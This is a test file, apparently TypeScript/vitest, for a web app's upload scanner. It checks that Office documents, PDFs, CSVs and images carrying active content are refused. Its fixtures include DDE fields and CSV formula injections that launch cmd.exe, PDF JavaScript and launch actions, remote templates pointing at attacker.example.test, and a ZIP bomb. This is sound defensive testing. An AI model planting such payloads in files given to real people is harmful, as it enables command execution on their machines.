import { deflateSync } from "node:zlib";
import { describe, expect, it } from "vitest";
import { checkContent, checkUpload } from "@/server/upload";
import { Budget, hasEicar } from "@/server/upload/limits";
import type { CheckCtx, Verdict } from "@/server/upload/types";
import { EICAR, docx, enc, pdf, streamObj, zip } from "./uploadFixtures";

/* SEC-18 phase A, now part of WS5's upload module (server/upload; server/scan.ts moved there): active content is refused before a file is
   stored. These are the SEC-18 cases, unchanged in what they send; WS5 changed what comes back (a refusal code and a detail for the audit
   log, and plain-language messages for people, lib/uploadPolicy.ts), so the expectations name codes and details instead of the old
   "it contains ..." sentences. Every sample is built here, in memory; none is real malware (EICAR is the industry's harmless test string). */
const ctx = (): CheckCtx => ({ surface: "evidence", depth: 0, budget: new Budget(), nested: () => null, local: (b) => (hasEicar(b) ? { code: "malware", detail: "EICAR test file" } : null) });
const ac = (ext: string, bytes: Uint8Array): Verdict => checkContent(ext, bytes, ctx());
const TYPES = `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`;
const DOC = `<w:document><w:body><w:p><w:r><w:t>Access review, synthetic</w:t></w:r></w:p></w:body></w:document>`;

describe("SEC-18: Office documents", () => {
  it("a plain document with a web link is accepted, stored or compressed", () => {
    expect(ac("docx", docx())).toBeNull();
    expect(ac("docx", docx({}, { deflate: true }))).toBeNull();
    expect(ac("docx", docx({ "word/media/image1.png": "png-bytes" }))).toBeNull();
  });
  it("macros are refused, by part or by a macro-enabled content type", () => {
    expect(ac("docx", docx({ "word/vbaProject.bin": "x" }))).toEqual({ code: "active-content", detail: "macros (vbaProject.bin)" });
    expect(ac("xlsx", zip({ "[Content_Types].xml": TYPES.replace("document.main", "sheet.macroEnabled.main"), "xl/workbook.xml": "<workbook/>" }))).toEqual({ code: "active-content", detail: "macro-enabled content type" });
  });
  it("ActiveX controls, OLE objects and embedded executables are refused", () => {
    expect(ac("docx", docx({ "word/activeX/activeX1.xml": "<ax/>" }))).toEqual({ code: "active-content", detail: "ActiveX controls" });
    expect(ac("docx", docx({ "word/embeddings/oleObject1.bin": "x" }))).toEqual({ code: "active-content", detail: "embedded OLE objects" });
    expect(ac("docx", docx({ "word/embeddings/payload.exe": "MZ" }))).toMatchObject({ code: "active-content", detail: expect.stringMatching(/embedded file that is not a document/) });
  });
  it("an embedded workbook (a chart's data) is checked the same way", () => {
    const clean = zip({ "[Content_Types].xml": TYPES, "xl/workbook.xml": "<workbook/>" });
    const bad = zip({ "[Content_Types].xml": TYPES, "xl/vbaProject.bin": "x" });
    expect(ac("docx", docx({ "word/embeddings/Microsoft_Excel_Worksheet1.xlsx": clean }))).toBeNull();
    expect(ac("docx", docx({ "word/embeddings/Microsoft_Excel_Worksheet1.xlsx": bad }))).toMatchObject({ code: "active-content", detail: expect.stringMatching(/macros/) });
  });
  it("remote templates, external pictures and external workbook links are refused; hyperlinks are not", () => {
    const remote = `<Relationships><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example.test/t.dotm" TargetMode="External"/></Relationships>`;
    expect(ac("docx", docx({ "word/_rels/settings.xml.rels": remote }))).toMatchObject({ detail: expect.stringMatching(/loads content from outside/) });
    const HYPERLINK = `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.test/policy" TargetMode="External"/></Relationships>`;
    const pic = HYPERLINK.replace("/hyperlink", "/image").replace("https://example.test/policy", "file://server.example.test/share/x.png");
    expect(ac("docx", docx({ "word/_rels/header1.xml.rels": pic }))).toMatchObject({ detail: expect.stringMatching(/loads content from outside/) });
  });
  it("DDE fields and DDE links are refused", () => {
    const dde = DOC.replace("<w:t>Access review, synthetic</w:t>", `<w:instrText xml:space="preserve"> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" </w:instrText>`);
    expect(ac("docx", docx({ "word/document.xml": dde }))).toEqual({ code: "active-content", detail: "DDE field" });
    expect(ac("docx", docx({ "word/document.xml": DOC.replace("<w:p>", `<w:fldSimple w:instr=" DDE cmd /c calc "/><w:p>`) }))).toEqual({ code: "active-content", detail: "DDE field" });
    expect(ac("xlsx", zip({ "[Content_Types].xml": TYPES, "xl/externalLinks/externalLink1.xml": `<externalLink><ddeLink ddeService="cmd" ddeTopic="/c calc"/></externalLink>` }))).toEqual({ code: "active-content", detail: "DDE link" });
  });
  it("ZIP bombs and broken containers are refused (fails closed)", () => {
    expect(ac("docx", docx({}, { fakeSize: { "word/document.xml": 80 * 1024 * 1024 } }))).toMatchObject({ code: "unsafe" });
    const bomb = docx({ "word/_rels/footer1.xml.rels": "<Relationships>" + " ".repeat(20 * 1024 * 1024) + "</Relationships>" }, { deflate: true });
    expect(bomb.length).toBeLessThan(80 * 1024);
    expect(ac("docx", bomb)).toMatchObject({ code: "unsafe" });
    expect(ac("docx", zip({ "word/document.xml": DOC }))).toEqual({ code: "mismatch", detail: "no [Content_Types].xml" });
    expect(ac("docx", new Uint8Array([0x50, 0x4b, 0x03, 0x04, 1, 2, 3]))).toMatchObject({ code: "unreadable" });
  });
});

describe("SEC-18: PDF", () => {
  it("a plain PDF with links and an open action (zoom) is accepted", () => {
    expect(ac("pdf", pdf("<< /Type /Catalog /Pages 2 0 R /OpenAction [3 0 R /Fit] >>", "<< /Type /Pages /Kids [] /Count 0 >>", "<< /Type /Annot /A << /S /URI /URI (https://example.test) >> >>"))).toBeNull();
  });
  it("JavaScript, launch actions, attached files, Flash and XFA are refused", () => {
    expect(ac("pdf", pdf("<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>"))).toEqual({ code: "active-content", detail: "JavaScript" });
    expect(ac("pdf", pdf("<< /Type /Action /S /Launch /F (cmd.exe) >>"))).toEqual({ code: "active-content", detail: "launch action" });
    expect(ac("pdf", pdf("<< /Type /Catalog /Names << /EmbeddedFiles 4 0 R >> >>"))).toEqual({ code: "active-content", detail: "attached files" });
    expect(ac("pdf", pdf("<< /Type /Annot /Subtype /RichMedia >>"))).toEqual({ code: "active-content", detail: "rich media (Flash)" });
    expect(ac("pdf", pdf("<< /Type /Catalog /AcroForm << /XFA 5 0 R >> >>"))).toEqual({ code: "active-content", detail: "XFA forms" });
  });
  it("names spelled with #xx escapes are decoded first", () => {
    expect(ac("pdf", pdf("<< /S /J#61vaScript /J#53 (x) >>"))).toEqual({ code: "active-content", detail: "JavaScript" });
  });
  it("JavaScript hidden in a compressed object stream is found", () => {
    const inner = enc("4 0 << /S /JavaScript /JS (app.alert(1)) >>");
    expect(ac("pdf", pdf(streamObj(3, "/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", deflateSync(inner))))).toEqual({ code: "active-content", detail: "JavaScript" });
    expect(ac("pdf", pdf(streamObj(3, "/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", deflateSync(enc("4 0 << /Type /Page >>")))))).toBeNull();
  });
  it("binary content that happens to contain the bytes /JS is not mistaken for JavaScript", () => {
    expect(ac("pdf", pdf(streamObj(3, "/Subtype /Image /Filter /DCTDecode", enc("\xff\xd8 /JS /Launch binary \x00\x01"))))).toBeNull();
  });
  it("what cannot be read is refused: encryption (always, since WS5), unknown compression, hidden structure", () => {
    expect(ac("pdf", pdf("<< /Encrypt 9 0 R >>", streamObj(3, "/Type /ObjStm /Filter /FlateDecode", deflateSync(enc("x")))))).toMatchObject({ code: "encrypted" });
    expect(ac("pdf", pdf("<< /Encrypt 9 0 R >>"))).toMatchObject({ code: "encrypted" }); // SEC-18 let this one through; WS5 refuses every encrypted PDF
    expect(ac("pdf", pdf(streamObj(3, "/Type /ObjStm /Filter /LZWDecode", enc("x"))))).toMatchObject({ code: "unreadable", detail: expect.stringMatching(/compression/) });
    expect(ac("pdf", pdf(streamObj(3, "/Type /Obj#53tm /Filter /FlateDecode", deflateSync(enc("x")))))).toMatchObject({ code: "unreadable", detail: expect.stringMatching(/escapes/) });
    expect(ac("pdf", pdf(streamObj(3, "/Type /ObjStm /Filter /FlateDecode", enc("not deflate data"))))).toMatchObject({ code: "unreadable" });
  });
});

describe("SEC-18: pictures, CSV and the EICAR test file", () => {
  const pngOf = (w: number, h: number) => { const b = Buffer.alloc(33); Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]).copy(b); b.writeUInt32BE(13, 8); b.write("IHDR", 12, "latin1"); b.writeUInt32BE(w, 16); b.writeUInt32BE(h, 20); return new Uint8Array(b); };
  const jpegOf = (w: number, h: number) => new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0, 4, 0, 0, 0xff, 0xc0, 0, 11, 8, h >> 8, h & 255, w >> 8, w & 255, 1, 1, 0x11, 0, 0xff, 0xd9]);
  it("pictures over 40 megapixels or 20,000 pixels on a side are refused", () => {
    expect(ac("png", pngOf(1920, 1080))).toBeNull();
    expect(ac("png", pngOf(30_000, 10))).toMatchObject({ code: "unsafe" });
    expect(ac("png", pngOf(8_000, 8_000))).toMatchObject({ code: "unsafe" });
    expect(ac("jpg", jpegOf(1920, 1080))).toBeNull();
    expect(ac("jpeg", jpegOf(10_000, 10_000))).toMatchObject({ code: "unsafe" });
  });
  it("CSV cells a spreadsheet would run are refused; numbers and text are not", () => {
    expect(ac("csv", enc("control,owner,score\nIAM-1,Jordan,-5\nGOV-1,\"Priya, N\",+3\nnote,- bullet text,ok\n"))).toBeNull();
    expect(ac("csv", enc("a,b\n=cmd|' /C calc'!A0,x\n"))).toMatchObject({ code: "active-content", detail: expect.stringMatching(/formula/) });
    expect(ac("csv", enc("a,b\nx,@SUM(1+1)*cmd|' /C calc'!A0\n"))).toMatchObject({ code: "active-content" });
    expect(ac("csv", enc("a,b\nx,+HYPERLINK(\"https://attacker.example.test\")\n"))).toMatchObject({ code: "active-content" });
    expect(ac("csv", enc("a;b\nx;-IMPORTXML(1)\n"))).toMatchObject({ code: "active-content" });
  });
  it("the EICAR test file is refused whatever its type", async () => {
    expect(ac("txt", enc(EICAR))).toEqual({ code: "malware", detail: "EICAR test file" });
    expect(await checkUpload({ name: "eicar.txt", bytes: enc(EICAR), surface: "evidence", maxBytes: 4 * 1024 * 1024 }, null, 0)).toMatchObject({ ok: false, code: "malware", message: "This file was flagged by the malware scanner." });
  });
  it("the full check passes clean files and keeps its earlier checks first", async () => {
    const run = (name: string, bytes: Uint8Array) => checkUpload({ name, bytes, surface: "evidence", maxBytes: 4 * 1024 * 1024 }, null, 0);
    expect(await run("review.docx", docx())).toMatchObject({ ok: true, name: "review.docx", ext: "docx" });
    expect(await run("notes.txt", enc("Synthetic notes"))).toMatchObject({ ok: true, ext: "txt" });
    expect(await run("macro.exe", docx())).toMatchObject({ ok: false, code: "type-blocked" });
    expect(await run("x.pdf", enc("not a pdf"))).toMatchObject({ ok: false, code: "mismatch" });
  });
});

/* Through the routes, as /api runs them: the evidence upload refuses active content with 422, records it in the company's audit log (who,
   the file name, the surface and the reason code) and as a security event, and stores nothing. (Trust Center, knowledge-base and vendor
   portal uploads use the same acceptUpload; see upload-routes.test.ts and ws-group8b.test.ts.) */
describe("SEC-18: refusals through the evidence upload route", async () => {
  const { COOKIE, handle } = await import("@/server/core");
  const { MemoryAuth, MemoryStore } = await import("@/server/memory");
  const { MemoryDirectory } = await import("@/server/directory");
  const { MemoryPlatform } = await import("@/server/platform");
  const { MemorySupport } = await import("@/server/support");
  const { MemoryWsStore } = await import("@/server/ws/store");
  const { MemoryFileStore } = await import("@/server/ws/files");
  const { totpAt } = await import("@/lib/totp");
  const { vi } = await import("vitest");
  const ORIGIN = "https://app.example.test"; const PW = "Lantern-orbit-Quince-71"; const clock = 1_800_000_000_000;
  it("a macro document is refused, audited, logged and not stored; a clean one is stored", async () => {
    const auth = new MemoryAuth(() => clock); const store = new MemoryStore(() => clock); const dir = new MemoryDirectory(store);
    const plat = new MemoryPlatform(store, dir); const files = new MemoryFileStore();
    const d = { auth, store, dir, plat, sup: new MemorySupport(store, dir, plat), ws: new MemoryWsStore(store), files, site: { origin: ORIGIN, rpId: "app.example.test" }, secret: "x".repeat(40), now: () => clock };
    const acme = dir.addCompany("acme-eu", "Acme Test Co");
    const call = (method: string, path: string, body: Record<string, unknown> = {}, cookie?: string, raw?: Uint8Array) => handle(d, { method, path: path.split("/"), body, ip: "198.51.100.7", raw,
      cookies: cookie ? { [COOKIE]: cookie } : {}, headers: { origin: ORIGIN, "content-type": raw ? "application/octet-stream" : "application/json", "user-agent": "Mozilla/5.0 Chrome/140" } });
    const id = await auth.createUser("jordan@acme.example", PW, "Jordan Avery"); await auth.confirmUser(id);
    await store.insertProfile({ id, email: "jordan@acme.example", person: "Jordan Avery", status: "Active", requestedAt: clock }); dir.addMember(acme, id, "admin");
    const st = await call("POST", "auth/sign-in", { email: "jordan@acme.example", password: PW });
    const v = await call("POST", "auth/sign-in/verify", { ticket: (st.body as { ticket: string }).ticket, code: await totpAt(auth.secretOf("jordan@acme.example")!, clock) });
    const cookie = v.cookies![0].match(new RegExp(`${COOKIE}=([^;]*)`))![1];
    const ev = (await call("POST", "ws/evidence", { name: "Access review Q3", type: "Report", note: "Synthetic" }, cookie)).body as { id: string };
    const warn = vi.spyOn(console, "warn").mockImplementation(() => undefined);
    try {
      const bad = await call("POST", `ws/evidence/${ev.id}/files`, { name: "review.docx" }, cookie, docx({ "word/vbaProject.bin": "x" }));
      expect(bad.status).toBe(422); expect((bad.body as { error: string }).error).toMatch(/^This file contains macros, scripts/);
      expect(store.auditLog.filter((x) => x.action === "file.refused").map((x) => [x.actor, x.target])).toEqual([["Jordan Avery", "Evidence: review.docx: active-content (macros (vbaProject.bin))"]]);
      const events = warn.mock.calls.map((c) => JSON.parse(String(c[0]))).filter((e) => e.event === "upload.refused");
      expect(events).toHaveLength(1); expect(events[0]).toMatchObject({ status: 422, route: "POST ws/evidence/:id/files", ip: "198.51.100.7" });
      expect(files.files.size).toBe(0);
      expect((await call("POST", `ws/evidence/${ev.id}/files`, { name: "review.docx" }, cookie, docx())).status).toBe(200);
      expect(files.files.size).toBe(1);
    } finally { warn.mockRestore(); }
  });
});
